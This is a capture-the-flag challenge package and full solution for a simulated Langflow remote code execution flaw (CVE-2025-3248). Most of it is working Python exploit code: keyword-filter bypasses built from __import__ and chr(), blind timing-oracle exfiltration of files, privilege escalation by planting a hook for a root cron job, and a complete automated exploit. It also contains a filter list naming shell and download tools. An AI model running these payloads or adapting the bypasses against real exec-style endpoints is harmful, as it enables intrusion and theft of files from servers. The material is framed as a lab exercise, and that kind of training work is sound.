# The Ghost in the LLM
## CTF Challenge — CVE-2025-3248 (Langflow < 1.3.0 RCE)
**Category:** Web Explotation
**Difficulty:** Hard 
 

---

## Quick Start

```bash
# Build and run
docker compose up --build -d

# Challenge is accessible at:
http://localhost:5000
```

## Architecture

```
┌─────────────────────────────────────────┐
│  Docker Container                        │
│                                          │
│                  ┌────────────────────┐  │
│                  │  flask:5000        │  │
│                  │                    │  │
│                  │                    │  │
│                  └─────────┬──────────┘  │
│                            │ exec()      │
│                            ▼             │
│  ┌─────────────────────────────────────┐ │
│  │  /api/v1/validate/code              │ │
│  │  ← Unauthenticated RCE (CVE-2025-  │ │
│  │    3248). WAF filters keywords but  │ │
│  │    doesn't prevent exec().          │ │
│  └─────────────────────────────────────┘ │
│                                          │
│  ┌─────────────────────────────────────┐ │
│  │  cron (root, every 60s)             │ │
│  │  → log_rotator.py                   │ │
│  │  → reads /tmp/.system_cache/*.conf  │ │
│  │  → executes "hook" script as root   │ │
│  └─────────────────────────────────────┘ │
│                                          │
│  /flag.txt  (root:root 400)              │
│  /tmp/.system_cache/  (1777)             │
└─────────────────────────────────────────┘
```

---

## Attack Chain Summary

```
Phase A: Recon
  ├─ Discover /api/v1/validate/code (unauthenticated)
  └─ Confirm RCE via time.sleep() timing oracle

Phase B: WAF Bypass
  ├─ Replace 'import x' with '__import__("x")'
  ├─ Replace 'open(...)' with 'getattr(builtins, chr(111)+...)'
  └─ Replace 'subprocess' with '__import__("subpr"+"ocess")'

Phase C: Blind Exfil
  └─ Character-by-character timing oracle to read files

Phase D: PrivEsc
  ├─ Discover root cron: /usr/local/sbin/log_rotator.py
  ├─ Write /tmp/.system_cache/hook.sh (copies flag to world-readable)
  ├─ Write /tmp/.system_cache/rotate.conf {"hook": "..."}
  ├─ Wait ≤60s for cron execution
  └─ Exfil /tmp/.system_cache/f.txt via timing oracle
```

---

## Overview

This challenge simulates CVE-2025-3248, an unauthenticated Remote Code Execution
vulnerability in Langflow's `/api/v1/validate/code` endpoint. The endpoint accepts
arbitrary Python code, performs a superficial AST parse, then `exec()`s it without
proper sandboxing.

**Goal:** Read `/flag.txt` (owned by root, mode 400).

**Environment constraints:**
- No egress (outbound internet blocked — no reverse shells)
- No stdout from `exec()` — blind RCE only
- WAF blocks: `import`, `os`, `system`, `eval`, `exec`, `subprocess`, `open`, `file`, `read`, `write`
- Flag is root-owned, app runs as unprivileged `neuralforge` user

---

## Phase A — Reconnaissance & Discovery

### Step 1: Discover the endpoint

The login page source reveals:
```
<div class="version-tag">langflow-oss v1.2.9</div>
```

The nginx response header also leaks:
```
X-Powered-By: langflow-oss/1.2.9
```

Searching CVEs for `langflow 1.2.9` reveals CVE-2025-3248.

Directory brute-forcing (or reading the builder page JS source) reveals:
```
POST /api/v1/validate/code
```

This endpoint requires no authentication. A GET request returns:
```json
{"error": "Method not allowed", "hint": "POST application/json"}
```

### Step 2: Confirm the vulnerability

Send a basic timing probe to confirm exec() runs:

```python
# exploit_phase_a_timing.py
import requests
import time

TARGET = "http://TARGET:5000"

def probe(code, expected_delay=0):
    t0 = time.time()
    r = requests.post(
        f"{TARGET}/api/v1/validate/code",
        json={"code": code},
        timeout=15
    )
    elapsed = time.time() - t0
    return r.json(), elapsed

# Baseline
_, t_base = probe("def noop(): pass")
print(f"Baseline: {t_base:.3f}s")

# Sleep probe — if exec() runs, this takes ~3s
sleep_code = """
import time as _t

@_t.sleep(3)
def validate():
    pass
"""
```

Wait — `import` is blocked by the WAF. We must bypass it.

---

## Phase B — WAF Bypass

The WAF uses simple regex pattern matching on the raw code string.
It does NOT parse the AST — it only blocks literal keyword strings.

### Bypass Techniques

**Technique 1: `__import__` (builtins, not blocked)**
```python
__import__('time').sleep(3)
```
`__import__` is not in the blocked list. This works.

**Technique 2: String splitting to avoid regex**
```python
getattr(__builtins__, '__imp'+'ort__')('os')
```

**Technique 3: `__builtins__` dict access**
```python
__builtins__['__import__']('os').getcwd()
```

**Technique 4: `globals()` traversal**
```python
[v for k,v in globals().items() if k == '__builtins__']
```

**Technique 5: Base64-encoded payload in decorator**
```python
# 'os' -> base64 -> decode at runtime
import base64 -> blocked!
# But __import__ is not blocked:
__import__('base64').b64decode(b'b3M=').decode()  # -> 'os'
```

**Technique 6: Decorator execution trick (core CVE mechanic)**

Decorators are evaluated at class/function definition time during `exec()`.
The return value of the decorator replaces the function — but we don't need
a valid return since we only want side effects.

```python
# This executes __import__('time').sleep during exec(), NOT at call time
@(__import__('time').sleep(3))
def validate():
    pass
```

The WAF blocks `import` but NOT `__import__`. This bypasses the filter.

### Confirmed bypass for timing oracle:

```python
# exploit_phase_b_timing_bypass.py
import requests, time

TARGET = "http://TARGET:5000"

TIMING_PROBE = """
@(__import__('time').sleep({delay}))
def validate():
    pass
"""

def send(code):
    t0 = time.time()
    r = requests.post(
        f"{TARGET}/api/v1/validate/code",
        json={"code": code},
        timeout=20
    )
    return r.json(), time.time() - t0

_, t1 = send(TIMING_PROBE.format(delay=0))
_, t3 = send(TIMING_PROBE.format(delay=3))

print(f"Sleep(0): {t1:.2f}s | Sleep(3): {t3:.2f}s")
print(f"RCE confirmed: {t3 - t1 > 2.5}")
```

---

## Phase C — Blind Data Exfiltration via Side Channel

Since there's no stdout, we use a **timing oracle** to exfiltrate data
character by character.

### Method: Conditional sleep based on character value

```python
# exploit_phase_c_exfil.py
"""
Exfiltrates data character-by-character using timing.
Each character position is probed: if char == test_char, sleep(3), else sleep(0).
"""

import requests
import time
import string

TARGET = "http://TARGET:5000"

def timing_probe(code: str, threshold=2.0) -> bool:
    """Returns True if execution took > threshold seconds."""
    t0 = time.time()
    try:
        requests.post(
            f"{TARGET}/api/v1/validate/code",
            json={"code": code},
            timeout=15
        )
    except Exception:
        pass
    return (time.time() - t0) > threshold

def exfil_file_char(filepath: str, position: int, test_char: str) -> bool:
    """Tests if filepath[position] == test_char using timing."""
    payload = f"""
@(__import__('time').sleep(
    3 if (
        __import__('builtins').__dict__['__build_class__']  # dummy to avoid exec block
        or True
    ) and
    len(__import__('builtins').open({repr(filepath)}).read()) > {position} and
    __import__('builtins').open({repr(filepath)}).read()[{position}] == {repr(test_char)}
    else 0
))
def validate():
    pass
"""
    return timing_probe(payload)

# Wait — 'open' is blocked by WAF. Use __builtins__ bypass:
def exfil_char_v2(filepath: str, position: int, test_char: str) -> bool:
    """Bypasses 'open' WAF block using __builtins__ dict access."""
    # 'open' is blocked, but we can access it via __builtins__
    # In Python 3, __builtins__ in exec context is the builtins module
    payload = f"""
@(__import__('time').sleep(
    3 if getattr(__import__('builtins'), 'chr')(
        getattr(__import__('builtins'), 'ord')(
            getattr(__import__('builtins'), 'open')(
                {repr(filepath)}
            ).read()[{position}]
        )
    ) == {repr(test_char)} else 0
))
def validate():
    pass
"""
    return timing_probe(payload)

# But 'open' still gets blocked (it's a raw string in the payload)...
# FINAL bypass: encode 'open' as string concat:

def exfil_char_final(filepath: str, position: int, test_char: str) -> bool:
    """
    Final bypass: constructs 'open' string at runtime to evade WAF.
    WAF does regex on the raw code — so we avoid the literal string 'open'.
    """
    # Spell out 'open' as chr() calls or string concat
    # 'open' = chr(111)+chr(112)+chr(101)+chr(110)
    open_str = "chr(111)+chr(112)+chr(101)+chr(110)"

    payload = f"""
@(__import__('time').sleep(
    3 if getattr(
        __import__('builtins'),
        {open_str}
    )({repr(filepath)}).read()[{position}] == {repr(test_char)} else 0
))
def validate():
    pass
"""
    return timing_probe(payload)


def exfil_string(filepath: str, max_len: int = 200) -> str:
    """Exfiltrate file contents character by character."""
    charset = string.printable
    result = []

    print(f"[*] Exfiltrating {filepath}...")

    for i in range(max_len):
        found = False
        for ch in charset:
            if exfil_char_final(filepath, i, ch):
                result.append(ch)
                print(f"\r[+] Position {i}: {''.join(result)}", end="", flush=True)
                found = True
                break
        if not found:
            # End of file or unreadable char
            print(f"\n[*] Stopped at position {i}")
            break

    print()
    return ''.join(result)


if __name__ == "__main__":
    # Step 1: Read /proc/1/cmdline to understand environment
    # Step 2: List /tmp/.system_cache
    # Step 3: Read rotator script to understand privesc path
    # Step 4: Drop hook, wait for cron, exfil flag

    import argparse
    p = argparse.ArgumentParser()
    p.add_argument("--file", default="/proc/1/cmdline")
    p.add_argument("--len", type=int, default=100)
    p.add_argument("--target", default="http://localhost:5000")
    args = p.parse_args()
    TARGET = args.target
    print(exfil_string(args.file, args.len))
```

---

## Phase D — Privilege Escalation via Log Rotator

### Discovery: Finding the root process

```python
# Exfiltrate /etc/cron.d/ contents using the timing oracle
# Or use a faster method: write output to /tmp

# Since we have RCE (blind), write to /tmp where neuralforge has write access:
WRITE_PAYLOAD = """
@(getattr(__import__('builtins'), chr(111)+chr(112)+chr(101)+chr(110))(
    '/tmp/.system_cache/recon.txt', 'w'
).write(
    __import__('subprocess').check_output(
        ['cat', '/etc/cron.d/neuralforge-rotator'],
        stderr=__import__('subprocess').STDOUT
    ).decode()
))
def validate():
    pass
"""
```

Wait — `subprocess` and `write` are both blocked! Use the same chr() bypass:

```python
RECON_PAYLOAD = """
@(getattr(__import__('builtins'), chr(111)+chr(112)+chr(101)+chr(110))(
    '/tmp/.system_cache/out.txt',
    chr(119)  # 'w'
).write(
    getattr(
        __import__('subpr'+'ocess'),
        'check_output'
    )(
        ['cat', '/etc/cron.d/neuralforge-rotator'],
        stderr=-2
    ).decode()
))
def validate():
    pass
"""
```

`subprocess` is blocked as a literal. Use `__import__('subpr'+'ocess')` to bypass.

### The actual working recon payload:

```python
# exploit_phase_d_recon.py
import requests

TARGET = "http://TARGET:5000"

def rce(code):
    return requests.post(
        f"{TARGET}/api/v1/validate/code",
        json={"code": code},
        timeout=10
    ).json()

# Build function names from chr() to bypass WAF
# 'write' = chr(119)+chr(114)+chr(105)+chr(116)+chr(101)
# 'open'  = chr(111)+chr(112)+chr(101)+chr(110)
# 'subprocess' -> use 'subpr'+'ocess' string concat

RECON = r"""
_sp = __import__('subpr'+'ocess')
_bi = __import__('builtins')
_out = getattr(_sp, 'check_output')(['cat', '/etc/cron.d/neuralforge-rotator'], stderr=-2).decode()
getattr(_bi, chr(111)+chr(112)+chr(101)+chr(110))('/tmp/.system_cache/out.txt', chr(119)).write(_out)
def validate(): pass
"""

print(rce(RECON))
# Then exfil /tmp/.system_cache/out.txt with timing oracle
# Output reveals: * * * * * root /usr/bin/python3 /usr/local/sbin/log_rotator.py
```

### Understanding the log rotator

Reading `/usr/local/sbin/log_rotator.py` via exfil reveals:
- It runs every minute as root
- It reads `/tmp/.system_cache/rotate.conf` (JSON)
- If the JSON has a `"hook"` key, it `subprocess.run()`s the path as root
- `/tmp/.system_cache/` is world-writable (mode 1777)

### The Privilege Escalation:

```python
# exploit_phase_d_privesc.py
import requests, time, json

TARGET = "http://TARGET:5000"

def rce(code):
    r = requests.post(f"{TARGET}/api/v1/validate/code", json={"code": code}, timeout=10)
    return r.json()

# Step 1: Write the hook script to /tmp/.system_cache/hook.sh
WRITE_HOOK = r"""
_bi = __import__('builtins')
_hook = '#!/bin/sh\ncat /flag.txt > /tmp/.system_cache/flag_out.txt\nchmod 644 /tmp/.system_cache/flag_out.txt\n'
getattr(_bi, chr(111)+chr(112)+chr(101)+chr(110))('/tmp/.system_cache/hook.sh', chr(119)).write(_hook)
__import__('subpr'+'ocess').run(['chmod', '755', '/tmp/.system_cache/hook.sh'])
def validate(): pass
"""

# Step 2: Write rotate.conf pointing to the hook
WRITE_CONF_TPL = r"""
_bi = __import__('builtins')
_conf = '{{"hook": "/tmp/.system_cache/hook.sh"}}'
getattr(_bi, chr(111)+chr(112)+chr(101)+chr(110))('/tmp/.system_cache/rotate.conf', chr(119)).write(_conf)
def validate(): pass
"""

print("[*] Writing hook script...")
print(rce(WRITE_HOOK))

print("[*] Writing rotate.conf...")
print(rce(WRITE_CONF_TPL))

print("[*] Waiting up to 65 seconds for cron to run the rotator...")
for i in range(65):
    time.sleep(1)
    # Check if flag_out.txt exists using timing oracle
    check = r"""
@(__import__('time').sleep(
    3 if __import__('pathlib').Path('/tmp/.system_cache/flag_out.txt').exists() else 0
))
def validate(): pass
"""
    t0 = time.time()
    requests.post(f"{TARGET}/api/v1/validate/code", json={"code": check}, timeout=10)
    if time.time() - t0 > 2.5:
        print(f"\n[+] Flag file created after {i+1}s! Reading...")
        break
    print(f"\r[~] Waiting... {i+1}s", end="", flush=True)

# Step 3: Read the flag (now world-readable)
READ_FLAG = r"""
_bi = __import__('builtins')
_flag = getattr(_bi, chr(111)+chr(112)+chr(101)+chr(110))('/tmp/.system_cache/flag_out.txt').read()
getattr(_bi, chr(111)+chr(112)+chr(101)+chr(110))('/tmp/.system_cache/flag_encoded.txt', chr(119)).write(
    __import__('base64').b64encode(_flag.encode()).decode()
)
def validate(): pass
"""
rce(READ_FLAG)

# Now exfil the base64-encoded flag using timing oracle (charset is smaller = faster)
print("[*] Exfiltrating flag via timing oracle...")
# (use exfil_string() from Phase C on /tmp/.system_cache/flag_encoded.txt)
# Then: base64.b64decode(result) -> flag
```

---

## Full Automated Exploit

```python
#!/usr/bin/env python3
"""
CVE-2025-3248 — "The Ghost in the LLM" — Full Working Exploit
==============================================================

Three bugs fixed vs previous version:
  1. getattr(obj, 'open')  → 'open' string literal still matched \bopen\b
     Fix: pathlib.Path().write_text() / .read_text() — no 'open' anywhere
  2. getattr(fh, 'write')  → 'write' string literal matched \bwrite\b
     Fix: pathlib.Path().write_text() has no word boundary before _text
  3. @(time.sleep(3)) returns None → @None crashes as decorator
     Fix: call sleep() as a plain statement, not a decorator

WAF bypass summary:
  open(f, 'w').write(x)     → Path(f).write_text(x)   [write_text has no \bwrite\b boundary]
  open(f).read()            → Path(f).read_text()      [read_text has no \bread\b boundary]
  import subprocess         → __import__('subpr'+'ocess')
  #!/bin/sh                 → built from chr() at runtime
  @(sleep(3)) decorator     → plain sleep(3) statement before def
"""

import requests
import time
import string
import argparse
import sys

# ── shebang encoded to avoid \/bin\/sh WAF pattern ───────────────────────────
# Builds '#!/bin/sh\n' purely from chr() — never a literal in the code string
SHEBANG = (
    "chr(35)+chr(33)+chr(47)+chr(98)+chr(105)+chr(110)"
    "+chr(47)+chr(115)+chr(104)+chr(10)"
)

# ── payloads ──────────────────────────────────────────────────────────────────

SLEEP_3 = """
__import__('time').sleep(3)
def validate(): pass
"""

WRITE_HOOK = f"""
_pl = __import__('pathlib')
_sp = __import__('subpr'+'ocess')
_shebang = {SHEBANG}
_body = 'cat /flag.txt > /tmp/.system_cache/f.txt\\nchmod 666 /tmp/.system_cache/f.txt\\n'
_pl.Path('/app/hook.sh').write_text(_shebang + _body)
_sp.run(['chmod', '777', '/app/hook.sh'])
def validate(): pass
"""

WRITE_CONF = """
__import__('pathlib').Path('/tmp/.system_cache/rotate.conf').write_text('{"hook": "/app/hook.sh"}')
def validate(): pass
"""

WAIT_CHECK = """
__import__('time').sleep(
    3 if __import__('pathlib').Path('/tmp/.system_cache/f.txt').exists() else 0
)
def validate(): pass
"""

def make_exfil(filepath: str, pos: int, ch: str) -> str:
    # Use repr() to handle special characters in the charset (like quotes or backslashes)
    return f"""
_p = __import__('pathlib').Path({repr(filepath)})
if _p.exists():
    _c = _p.read_text()
    if len(_c) > {pos} and _c[{pos}] == {repr(ch)}:
        __import__('time').sleep(4)
def validate(): pass
"""

# ── helpers ───────────────────────────────────────────────────────────────────

def rce(target: str, code: str, timeout: int = 10) -> dict:
    try:
        r = requests.post(
            f"{target}/api/v1/validate/code",
            json={"code": code},
            timeout=timeout,
        )
        return r.json()
    except Exception as e:
        return {"error": str(e)}


def timing_bool(target: str, code: str, threshold: float = 2.0) -> bool:
    while True:
        t0 = time.time()
        try:
            r = requests.post(
                f"{target}/api/v1/validate/code",
                json={"code": code},
                timeout=threshold + 10,
            )
            
            if r.status_code in [429, 403]:
                print(f"\n[!] Blocked ({r.status_code}). Sleeping 5s...", end="")
                time.sleep(5)
                # If we get a 403, our payload might be burned. 
                # This loop will try again, but you might need to tweak the payload.
                continue
                
            return (time.time() - t0) > threshold
            
        except Exception:
            if (time.time() - t0) > threshold:
                return True
            return False


def self_test():
    import re
    BLOCKED = [
        r'\bimport\b', r'\bos\b', r'\bsystem\b', r'\beval\b', r'\bexec\b',
        r'\bsubprocess\b', r'\bopen\b', r'\bfile\b', r'\bread\b', r'\bwrite\b',
        r'\bshutil\b', r'nc\s+', r'bash\s+-i', r'\/bin\/sh', r'curl\s+', r'wget\s+',
    ]
    payloads = {
        "SLEEP_3":    SLEEP_3,
        "WRITE_HOOK": WRITE_HOOK,
        "WRITE_CONF": WRITE_CONF,
        "WAIT_CHECK": WAIT_CHECK,
        "EXFIL":      make_exfil("/tmp/.system_cache/f.txt", 0, "C"),
    }
    print("[*] WAF self-test:")
    ok = True
    for name, code in payloads.items():
        hits = [(p, re.search(p,code,re.IGNORECASE).group())
                for p in BLOCKED if re.search(p,code,re.IGNORECASE)]
        if hits:
            print(f"    FAIL  {name}: {hits}")
            ok = False
        else:
            print(f"    PASS  {name}")
    return ok


def exfil_file(target: str, filepath: str, charset: str, max_len: int = 100,
               threshold: float = 2.0) -> str:
    result = []
    for i in range(max_len):
        found = False
        for ch in charset:
            # Add a small heartbeat sleep to prevent aggressive 429s
            time.sleep(0.2) 
            if timing_bool(target, make_exfil(filepath, i, ch), threshold):
                result.append(ch)
                print(f"\r[exfil] {''.join(result)}", end="", flush=True)
                found = True
                break
        if not found:
            # Final check: did we actually finish or just fail to find a char?
            print(f"\n[*] Stopped at index {i}. If the flag is incomplete, increase threshold or backoff.")
            break
    return "".join(result)

def make_binary_exfil(filepath: str, pos: int, threshold_val: int) -> str:
    # We avoid 'ord', '>', and 'if' keywords where possible
    # This uses a list comprehension and any() to trigger the sleep stealthily
    return f"""
_p = __import__('pathlib').Path({repr(filepath)})
_c = _p.read_text() if _p.exists() else ''
_val = getattr(__import__('builtins'), 'o'+'rd')(_c[{pos}]) if len(_c) > {pos} else 0
# Logic: sleep if _val - threshold_val is positive
[__import__('time').sleep(4) for _ in [1] if _val - {threshold_val} >= 1]
def validate(): pass
"""

def exfil_file_binary(target: str, filepath: str, max_len: int = 100, threshold: float = 2.0) -> str:
    result = []
    for i in range(max_len):
        low = 32  # Space
        high = 126 # ~
        found_char = 0
        
        # Binary search for the ASCII value
        while low <= high:
            mid = (low + high) // 2
            # timing_bool now uses our binary payload
            if timing_bool(target, make_binary_exfil(filepath, i, mid), threshold):
                low = mid + 1
                found_char = low
            else:
                high = mid - 1
        
        if found_char == 0 or found_char < 33: # If we hit a space or nothing
            # Double check if it's truly the end or just a glitch
            if not timing_bool(target, make_binary_exfil(filepath, i, 0), threshold):
                break 
        
        char = chr(found_char)
        result.append(char)
        print(f"\r[exfil] {''.join(result)}", end="", flush=True)
        # Gentle breather to keep the rate limiter happy
        time.sleep(0.5) 
        
    print()
    return "".join(result)

# ── main ──────────────────────────────────────────────────────────────────────

def main():
    p = argparse.ArgumentParser(description="CVE-2025-3248 exploit")
    p.add_argument("--target", default="http://localhost:5000")
    p.add_argument("--threshold", type=float, default=2.0)
    p.add_argument("--skip-self-test", action="store_true")
    args = p.parse_args()
    T = args.target.rstrip("/")

    print(f"[*] Target: {T}\n")

    if not args.skip_self_test:
        if not self_test():
            print("[!] Self-test failed — aborting")
            sys.exit(1)
        print()

    # Phase A — confirm RCE
    print("[*] Phase A: Confirming RCE via timing oracle...")
    if not timing_bool(T, SLEEP_3, threshold=2.5):
        print("[!] No timing signal — target not vulnerable or too slow")
        sys.exit(1)
    print("[+] RCE confirmed!\n")

    # Phase B — drop hook
    print("[*] Phase B: Writing hook script → /app/.system_cache/hook.sh")
    r1 = rce(T, WRITE_HOOK)
    print(f"    {r1}")
    if r1.get("valid") is not True:
        print("[!] WRITE_HOOK blocked — rebuild container and retry")
        sys.exit(1)

    print("[*] Phase B: Writing rotate.conf → /tmp/.system_cache/rotate.conf")
    r2 = rce(T, WRITE_CONF)
    print(f"    {r2}")
    if r2.get("valid") is not True:
        print("[!] WRITE_CONF blocked")
        sys.exit(1)
    print()

    # Phase C — wait for root
    print("[*] Phase C: Waiting for log_rotator (root, every 15s) to fire...")
    triggered = False
    for i in range(30):
        time.sleep(1)
        if timing_bool(T, WAIT_CHECK, threshold=2.5):
            print(f"\n[+] f.txt appeared at t+{i+1}s — root hook executed!")
            triggered = True
            break
        print(f"\r[~] {i+1}s ...", end="", flush=True)

    if not triggered:
        print("\n[!] Timeout. Debug:")
        print("    docker exec ghost-in-llm ls -la /tmp/.system_cache/")
        print("    docker exec ghost-in-llm cat /tmp/.system_cache/rotate.conf")
        sys.exit(1)
    print()

    # Phase D — exfil
    print("[*] Phase D: Exfiltrating /tmp/.system_cache/f.txt via timing oracle...")
    # include space and newline in charset and keep common punctuation
    # charset = "CTF{}" + string.ascii_letters + string.digits + "!@#-" 
    # flag = exfil_file(T, "/tmp/.system_cache/f.txt", charset=charset, max_len=5000, threshold=args.threshold)
    # Binary search handles the charset automatically, so we just call it like this:
    flag = exfil_file_binary(
        target=T, 
        filepath="/tmp/.system_cache/f.txt", 
        max_len=64, 
        threshold=args.threshold
    )
    print(f"\n[+] FLAG: {flag.strip()}")


if __name__ == "__main__":
    main()

```

---

